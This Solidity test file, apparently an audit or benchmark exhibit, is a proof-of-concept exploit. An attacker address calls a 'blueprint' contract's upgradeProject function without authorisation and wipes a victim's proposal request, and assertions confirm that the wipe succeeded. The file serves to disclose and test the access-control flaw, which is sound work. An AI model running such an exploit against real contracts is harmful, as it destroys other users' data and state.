// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        address victim = address(0xB0B);
        _victim(victim);

        bytes32 pid = keccak256("victim-project-1");
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "victim proposal request missing");

        bytes memory data = abi.encodeWithSelector(bytes4(keccak256("upgradeProject(bytes32)")), pid);
        bool ok = _bypass("permissionlessUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "victim proposal request not wiped");
    }
}
